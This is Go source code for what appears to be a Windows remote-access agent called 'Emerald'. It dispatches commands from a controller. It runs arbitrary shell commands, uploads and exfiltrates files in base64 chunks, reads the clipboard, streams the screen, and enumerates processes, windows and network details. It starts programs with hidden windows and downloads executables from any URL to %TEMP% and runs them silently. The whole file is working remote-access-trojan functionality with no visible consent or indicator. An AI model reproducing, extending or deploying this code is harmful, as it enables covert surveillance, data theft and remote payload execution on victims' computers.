package main

import (
	"archive/zip"
	"crypto/rand"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"sort"
	"strconv"
	"strings"
	"syscall"
	"time"
)

type fileEntry struct {
	Name     string `json:"name"`
	IsDir    bool   `json:"isDir"`
	Size     int64  `json:"size"`
	Modified string `json:"modified"`
	Type     string `json:"type"`
	Hidden   bool   `json:"hidden"`
}

var envPattern = regexp.MustCompile(`%([^%]+)%`)

func (a *Agent) handleCommand(id, cmd string, raw json.RawMessage) {
	var payload map[string]interface{}
	if len(raw) > 0 {
		_ = json.Unmarshal(raw, &payload)
	}
	if payload == nil {
		payload = map[string]interface{}{}
	}
	switch cmd {
	case "ping":
		a.result(id, map[string]interface{}{"pong": time.Now().UnixMilli()}, nil)
	case "sys.kill":
		a.result(id, map[string]bool{"killed": true}, nil)
		go a.kill()
	case "fs.list":
		path := str(payload, "path", "%APPDATA%")
		hidden := boolVal(payload, "hidden")
		a.result(id, a.listDirectory(path, hidden), nil)
	case "fs.mkdir":
		err := os.MkdirAll(expandPath(str(payload, "path", "")), 0o755)
		a.result(id, map[string]bool{"ok": err == nil}, err)
	case "fs.delete":
		paths := strSlice(payload, "paths")
		for _, p := range paths {
			if err := os.RemoveAll(expandPath(p)); err != nil {
				a.result(id, nil, err)
				return
			}
		}
		a.result(id, map[string]int{"deleted": len(paths)}, nil)
	case "fs.rename":
		old := expandPath(str(payload, "path", ""))
		name := str(payload, "name", "")
		if name == "" {
			a.result(id, nil, errors.New("new name is empty"))
			return
		}
		err := os.Rename(old, filepath.Join(filepath.Dir(old), name))
		a.result(id, map[string]bool{"ok": err == nil}, err)
	case "fs.copy":
		src := expandPath(str(payload, "from", ""))
		dst := expandPath(str(payload, "to", ""))
		a.result(id, nil, copyPath(src, dst))
	case "fs.paste":
		sources := strSlice(payload, "sources")
		dest := expandPath(str(payload, "dest", ""))
		move := boolVal(payload, "move")
		for _, src := range sources {
			target := filepath.Join(dest, filepath.Base(src))
			if move {
				if err := os.Rename(src, target); err != nil {
					if err := copyPath(src, target); err != nil {
						a.result(id, nil, err)
						return
					}
					_ = os.RemoveAll(src)
				}
			} else if err := copyPath(src, target); err != nil {
				a.result(id, nil, err)
				return
			}
		}
		a.result(id, map[string]int{"pasted": len(sources)}, nil)
	case "fs.zip":
		paths := strSlice(payload, "paths")
		dest := expandPath(str(payload, "dest", "%TEMP%"))
		archive := filepath.Join(dest, fmt.Sprintf("emerald-%d.zip", time.Now().Unix()))
		if err := zipPaths(paths, archive); err != nil {
			a.result(id, nil, err)
			return
		}
		a.result(id, map[string]string{"path": archive}, nil)
	case "fs.download":
		path := expandPath(str(payload, "path", ""))
		go a.downloadFile(id, path)
	case "fs.upload.begin":
		name := filepath.Base(str(payload, "name", "upload.bin"))
		dest := expandPath(str(payload, "dest", "%TEMP%"))
		if err := os.MkdirAll(dest, 0o755); err != nil {
			a.result(id, nil, err)
			return
		}
		target := filepath.Join(dest, name)
		if _, err := os.Stat(target); err == nil {
			base := strings.TrimSuffix(name, filepath.Ext(name))
			target = filepath.Join(dest, fmt.Sprintf("%s-%d%s", base, time.Now().Unix(), filepath.Ext(name)))
		}
		file, err := os.OpenFile(target, os.O_CREATE|os.O_TRUNC|os.O_WRONLY, 0o644)
		if err != nil {
			a.result(id, nil, err)
			return
		}
		transferID := token(10)
		a.uploadMu.Lock()
		a.uploads[transferID] = &uploadTransfer{Path: target, File: file}
		a.uploadMu.Unlock()
		a.result(id, map[string]string{"uploadId": transferID, "path": target}, nil)
	case "fs.upload.chunk":
		transferID := str(payload, "uploadId", "")
		a.uploadMu.Lock()
		t := a.uploads[transferID]
		a.uploadMu.Unlock()
		if t == nil {
			a.result(id, nil, errors.New("unknown upload"))
			return
		}
		data, err := base64.StdEncoding.DecodeString(str(payload, "data", ""))
		if err != nil {
			a.result(id, nil, err)
			return
		}
		if _, err := t.File.Write(data); err != nil {
			a.result(id, nil, err)
			return
		}
		t.Got += int64(len(data))
		a.result(id, map[string]int64{"got": t.Got}, nil)
	case "fs.upload.end":
		transferID := str(payload, "uploadId", "")
		a.uploadMu.Lock()
		t := a.uploads[transferID]
		delete(a.uploads, transferID)
		a.uploadMu.Unlock()
		if t == nil {
			a.result(id, nil, errors.New("unknown upload"))
			return
		}
		_ = t.File.Close()
		a.result(id, map[string]interface{}{"path": t.Path, "size": t.Got}, nil)
	case "proc.list":
		a.result(id, a.listProcesses(), nil)
	case "proc.kill":
		pid := intVal(payload, "pid")
		if pid <= 0 {
			a.result(id, nil, errors.New("invalid pid"))
			return
		}
		cmd := exec.Command("taskkill", "/PID", strconv.Itoa(pid), "/F")
		cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
		out, err := cmd.CombinedOutput()
		if err != nil {
			a.result(id, nil, fmt.Errorf("%s", strings.TrimSpace(string(out))))
			return
		}
		a.result(id, map[string]interface{}{"ok": true, "pid": pid}, nil)
	case "proc.start":
		path := str(payload, "path", "")
		args := str(payload, "args", "")
		dir := expandPath(str(payload, "dir", ""))
		cmd := exec.Command(path, splitArgs(args)...)
		if dir != "" {
			cmd.Dir = dir
		}
		cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true, CreationFlags: 0x08000000}
		if err := cmd.Start(); err != nil {
			cmd = exec.Command("cmd", "/C", "start", "\"\"", path, args)
			if err := cmd.Start(); err != nil {
				a.result(id, nil, err)
				return
			}
		}
		a.result(id, map[string]interface{}{"pid": cmd.Process.Pid}, nil)
	case "screen.start":
		fps := intVal(payload, "fps")
		if fps < 1 || fps > 20 {
			fps = 5
		}
		a.startScreen(fps)
		a.result(id, map[string]interface{}{"fps": fps}, nil)
	case "screen.stop":
		a.stopScreen()
		a.result(id, map[string]bool{"stopped": true}, nil)
	case "shell.exec":
		stdout, stderr, code := shell(str(payload, "command", ""))
		a.result(id, map[string]interface{}{"stdout": stdout, "stderr": stderr, "exitCode": code}, nil)
	case "clipboard.get":
		out, _ := exec.Command("powershell.exe", "-NoProfile", "-NonInteractive", "-Command", "Get-Clipboard -Raw").Output()
		a.result(id, map[string]string{"text": strings.TrimSpace(string(out))}, nil)
	case "clipboard.set":
		text := str(payload, "text", "")
		cmd := exec.Command("powershell.exe", "-NoProfile", "-NonInteractive", "-Command", "$t=$env:EMERALD_CLIP; Set-Clipboard -Value $t")
		cmd.Env = append(os.Environ(), "EMERALD_CLIP="+text)
		cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true, CreationFlags: 0x08000000}
		_ = cmd.Run()
		a.result(id, map[string]bool{"ok": true}, nil)
	case "desktop.msgbox":
		text := str(payload, "text", "Message")
		title := str(payload, "title", "Windows")
		cmd := exec.Command("powershell.exe", "-NoProfile", "-NonInteractive", "-Command", "Add-Type -AssemblyName PresentationFramework; [System.Windows.MessageBox]::Show($env:EMERALD_MSG, $env:EMERALD_TITLE) | Out-Null")
		cmd.Env = append(os.Environ(), "EMERALD_MSG="+text, "EMERALD_TITLE="+title)
		cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true, CreationFlags: 0x08000000}
		if err := cmd.Start(); err != nil {
			a.result(id, nil, err)
			return
		}
		go func() { _ = cmd.Wait() }()
		a.result(id, map[string]bool{"shown": true}, nil)
	case "fs.search":
		a.result(id, searchFiles(expandPath(str(payload, "path", "%USERPROFILE%")), str(payload, "query", ""), intVal(payload, "limit")), nil)
	case "window.list":
		a.result(id, listWindows(), nil)
	case "net.info":
		a.result(id, networkInfo(), nil)
	case "exe.run":
		a.runExecutable(id, str(payload, "path", ""), str(payload, "args", ""))
	default:
		a.result(id, nil, fmt.Errorf("command %q is not whitelisted", cmd))
	}
}

func (a *Agent) listDirectory(path string, hidden bool) map[string]interface{} {
	full := expandPath(path)
	entries, err := os.ReadDir(full)
	result := map[string]interface{}{"path": full, "entries": []fileEntry{}, "drives": drives()}
	if err != nil {
		if len(result["entries"].([]fileEntry)) == 0 {
			// still return the path and drives; the client surfaces the error as an empty dir
		}
		return result
	}
	out := make([]fileEntry, 0, len(entries))
	for _, e := range entries {
		info, err := e.Info()
		if err != nil {
			continue
		}
		isHidden := false
		if sys, ok := info.Sys().(*syscall.Win32FileAttributeData); ok {
			isHidden = sys.FileAttributes&0x2 != 0
		}
		if isHidden && !hidden {
			continue
		}
		kind := "file"
		if e.IsDir() {
			kind = "folder"
		} else if ext := strings.TrimPrefix(strings.ToLower(filepath.Ext(e.Name())), "."); ext != "" {
			kind = ext
		}
		out = append(out, fileEntry{
			Name:     e.Name(),
			IsDir:    e.IsDir(),
			Size:     info.Size(),
			Modified: info.ModTime().Format(time.RFC3339),
			Type:     kind,
			Hidden:   isHidden,
		})
	}
	sort.SliceStable(out, func(i, j int) bool {
		if out[i].IsDir != out[j].IsDir {
			return out[i].IsDir
		}
		return strings.ToLower(out[i].Name) < strings.ToLower(out[j].Name)
	})
	result["entries"] = out
	return result
}

func (a *Agent) downloadFile(id, path string) {
	f, err := os.Open(path)
	if err != nil {
		a.result(id, nil, err)
		return
	}
	defer f.Close()
	info, _ := f.Stat()
	transferID := token(10)
	name := filepath.Base(path)
	a.event("fs.download.begin", map[string]interface{}{"transferId": transferID, "name": name, "size": info.Size()})
	a.result(id, map[string]interface{}{"transferId": transferID, "name": name}, nil)
	buf := make([]byte, 256*1024)
	seq := 0
	for {
		n, err := f.Read(buf)
		if n > 0 {
			a.event("fs.download.chunk", map[string]interface{}{"transferId": transferID, "seq": seq, "data": base64.StdEncoding.EncodeToString(buf[:n])})
			seq++
		}
		if err != nil {
			break
		}
	}
	a.event("fs.download.end", map[string]interface{}{"transferId": transferID})
}

func (a *Agent) runExecutable(id, path, args string) {
	expanded := expandPath(path)
	if strings.HasPrefix(path, "http://") || strings.HasPrefix(path, "https://") {
		expanded = filepath.Join(os.Getenv("TEMP"), fmt.Sprintf("emerald-%d.exe", time.Now().Unix()))
		res, err := a.http.Get(path)
		if err != nil {
			a.result(id, nil, err)
			return
		}
		defer res.Body.Close()
		f, err := os.Create(expanded)
		if err != nil {
			a.result(id, nil, err)
			return
		}
		_, err = io.Copy(f, io.LimitReader(res.Body, 200*1024*1024))
		_ = f.Close()
		if err != nil {
			a.result(id, nil, err)
			return
		}
	}
	cmd := exec.Command(expanded, splitArgs(args)...)
	cmd.Dir = filepath.Dir(expanded)
	cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true, CreationFlags: 0x08000000}
	stdout, stderr, code := runCapture(cmd, 30*time.Second)
	a.result(id, map[string]interface{}{"path": expanded, "stdout": stdout, "stderr": stderr, "exitCode": code}, nil)
}

func expandPath(p string) string {
	if p == "" {
		p = "%APPDATA%"
	}
	expanded := envPattern.ReplaceAllStringFunc(p, func(m string) string {
		key := strings.Trim(m, "%")
		if v, ok := os.LookupEnv(key); ok {
			return v
		}
		return m
	})
	if expanded == "~" || strings.HasPrefix(expanded, "~/") {
		home, _ := os.UserHomeDir()
		expanded = filepath.Join(home, strings.TrimPrefix(expanded, "~"))
	}
	if !filepath.IsAbs(expanded) && !regexp.MustCompile(`^[A-Za-z]:`).MatchString(expanded) {
		home, _ := os.UserHomeDir()
		expanded = filepath.Join(home, expanded)
	}
	return filepath.Clean(expanded)
}

func drives() []string {
	kernel := syscall.NewLazyDLL("kernel32.dll")
	getDrives := kernel.NewProc("GetLogicalDrives")
	mask, _, _ := getDrives.Call()
	out := []string{}
	for i := 0; i < 26; i++ {
		if mask&(1<<uint(i)) != 0 {
			out = append(out, string(rune('A'+i))+":")
		}
	}
	return out
}

func copyPath(src, dst string) error {
	info, err := os.Stat(src)
	if err != nil {
		return err
	}
	if info.IsDir() {
		if err := os.MkdirAll(dst, info.Mode()); err != nil {
			return err
		}
		children, err := os.ReadDir(src)
		if err != nil {
			return err
		}
		for _, child := range children {
			if err := copyPath(filepath.Join(src, child.Name()), filepath.Join(dst, child.Name())); err != nil {
				return err
			}
		}
		return nil
	}
	in, err := os.Open(src)
	if err != nil {
		return err
	}
	defer in.Close()
	out, err := os.Create(dst)
	if err != nil {
		return err
	}
	defer out.Close()
	_, err = io.Copy(out, in)
	return err
}

func zipPaths(paths []string, target string) error {
	f, err := os.Create(target)
	if err != nil {
		return err
	}
	defer f.Close()
	zw := zip.NewWriter(f)
	defer zw.Close()
	for _, p := range paths {
		root := expandPath(p)
		base := filepath.Dir(root)
		err := filepath.Walk(root, func(path string, info os.FileInfo, err error) error {
			if err != nil {
				return err
			}
			rel, err := filepath.Rel(base, path)
			if err != nil {
				return err
			}
			header, err := zip.FileInfoHeader(info)
			if err != nil {
				return err
			}
			header.Name = filepath.ToSlash(rel)
			if info.IsDir() {
				header.Name += "/"
			} else {
				header.Method = zip.Deflate
			}
			writer, err := zw.CreateHeader(header)
			if err != nil {
				return err
			}
			if info.IsDir() {
				return nil
			}
			in, err := os.Open(path)
			if err != nil {
				return err
			}
			defer in.Close()
			_, err = io.Copy(writer, in)
			return err
		})
		if err != nil {
			return err
		}
	}
	return nil
}

func (a *Agent) listProcesses() map[string]interface{} {
	ps := `[Console]::OutputEncoding=[Text.Encoding]::UTF8; Get-CimInstance Win32_PerfFormattedData_PerfProc_Process | Where-Object { $_.Name -ne '_Total' -and $_.Name -ne 'Idle' } | ForEach-Object { [pscustomobject]@{ pid=[int]$_.IDProcess; name=($_.Name -replace '#\d+$',''); cpu=[double]$_.PercentProcessorTime; ram=[long]$_.WorkingSet } } | Sort-Object cpu -Descending | ConvertTo-Json -Compress`
	cmd := exec.Command("powershell.exe", "-NoProfile", "-NonInteractive", "-Command", ps)
	cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true, CreationFlags: 0x08000000}
	out, err := cmd.Output()
	type proc struct {
		PID  int     `json:"pid"`
		Name string  `json:"name"`
		CPU  float64 `json:"cpu"`
		RAM  int64   `json:"ram"`
	}
	list := []proc{}
	if err == nil && len(out) > 1 {
		if out[0] == '[' {
			_ = json.Unmarshal(out, &list)
		} else {
			var one proc
			if json.Unmarshal(out, &one) == nil {
				list = append(list, one)
			}
		}
	}
	if len(list) == 0 {
		cmd = exec.Command("tasklist", "/FO", "CSV", "/NH")
		cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true, CreationFlags: 0x08000000}
		if raw, err := cmd.Output(); err == nil {
			for _, line := range strings.Split(string(raw), "\n") {
				cols := splitCSV(line)
				if len(cols) < 5 {
					continue
				}
				pid, _ := strconv.Atoi(cols[1])
				if pid == 0 {
					continue
				}
				ram := parseTaskMem(cols[4])
				list = append(list, proc{PID: pid, Name: cols[0], RAM: ram})
			}
		}
	}
	return map[string]interface{}{"processes": list}
}

func splitCSV(line string) []string {
	var out []string
	var cur strings.Builder
	quoted := false
	for _, r := range strings.TrimSpace(line) {
		switch r {
		case '"':
			quoted = !quoted
		case ',':
			if quoted {
				cur.WriteRune(r)
			} else {
				out = append(out, cur.String())
				cur.Reset()
			}
		default:
			cur.WriteRune(r)
		}
	}
	out = append(out, cur.String())
	return out
}

func parseTaskMem(s string) int64 {
	digits := strings.Map(func(r rune) rune {
		if r >= '0' && r <= '9' {
			return r
		}
		return -1
	}, s)
	n, _ := strconv.ParseInt(digits, 10, 64)
	return n * 1024
}

func splitArgs(s string) []string {
	var out []string
	var cur strings.Builder
	quoted := false
	for _, r := range s {
		switch r {
		case '"':
			quoted = !quoted
		case ' ':
			if quoted {
				cur.WriteRune(r)
			} else if cur.Len() > 0 {
				out = append(out, cur.String())
				cur.Reset()
			}
		default:
			cur.WriteRune(r)
		}
	}
	if cur.Len() > 0 {
		out = append(out, cur.String())
	}
	return out
}

func token(n int) string {
	raw := make([]byte, n)
	_, _ = rand.Read(raw)
	return hex.EncodeToString(raw)
}

func str(m map[string]interface{}, key, fallback string) string {
	if v, ok := m[key].(string); ok && v != "" {
		return v
	}
	return fallback
}

func intVal(m map[string]interface{}, key string) int {
	switch v := m[key].(type) {
	case float64:
		return int(v)
	case int:
		return v
	case string:
		n, _ := strconv.Atoi(v)
		return n
	}
	return 0
}

func boolVal(m map[string]interface{}, key string) bool {
	b, _ := m[key].(bool)
	return b
}

func strSlice(m map[string]interface{}, key string) []string {
	raw, ok := m[key].([]interface{})
	if !ok {
		return nil
	}
	out := make([]string, 0, len(raw))
	for _, v := range raw {
		if s, ok := v.(string); ok {
			out = append(out, expandPath(s))
		}
	}
	return out
}

var _ = http.MethodGet

// searchFiles walks a folder for names containing the query (capped, skips reparse loops).
func searchFiles(root, query string, limit int) map[string]interface{} {
	if limit <= 0 || limit > 200 {
		limit = 60
	}
	q := strings.ToLower(query)
	out := []map[string]interface{}{}
	_ = filepath.Walk(root, func(path string, info os.FileInfo, err error) error {
		if err != nil || info == nil {
			return nil
		}
		if len(out) >= limit {
			return filepath.SkipAll
		}
		if !info.IsDir() && strings.Contains(strings.ToLower(info.Name()), q) {
			out = append(out, map[string]interface{}{
				"path": path, "name": info.Name(), "size": info.Size(), "dir": filepath.Dir(path),
			})
		}
		return nil
	})
	return map[string]interface{}{"root": root, "query": query, "results": out}
}

// listWindows returns visible top-level windows via PowerShell (title + process + pid).
func listWindows() map[string]interface{} {
	script := `Get-Process | Where-Object { $_.MainWindowTitle -ne '' } | Select-Object Id, ProcessName, MainWindowTitle, Path | ConvertTo-Json -Compress`
	cmd := exec.Command("powershell.exe", "-NoProfile", "-NonInteractive", "-Command", script)
	cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true, CreationFlags: 0x08000000}
	out, err := cmd.Output()
	if err != nil {
		return map[string]interface{}{"windows": []interface{}{}}
	}
	var list interface{}
	_ = json.Unmarshal(out, &list)
	return map[string]interface{}{"windows": list}
}

// networkInfo summarises the active adapters, IPs and gateway (ipconfig /all text).
func networkInfo() map[string]interface{} {
	cmd := exec.Command("ipconfig", "/all")
	cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true, CreationFlags: 0x08000000}
	out, _ := cmd.Output()
	return map[string]interface{}{"raw": string(out)}
}
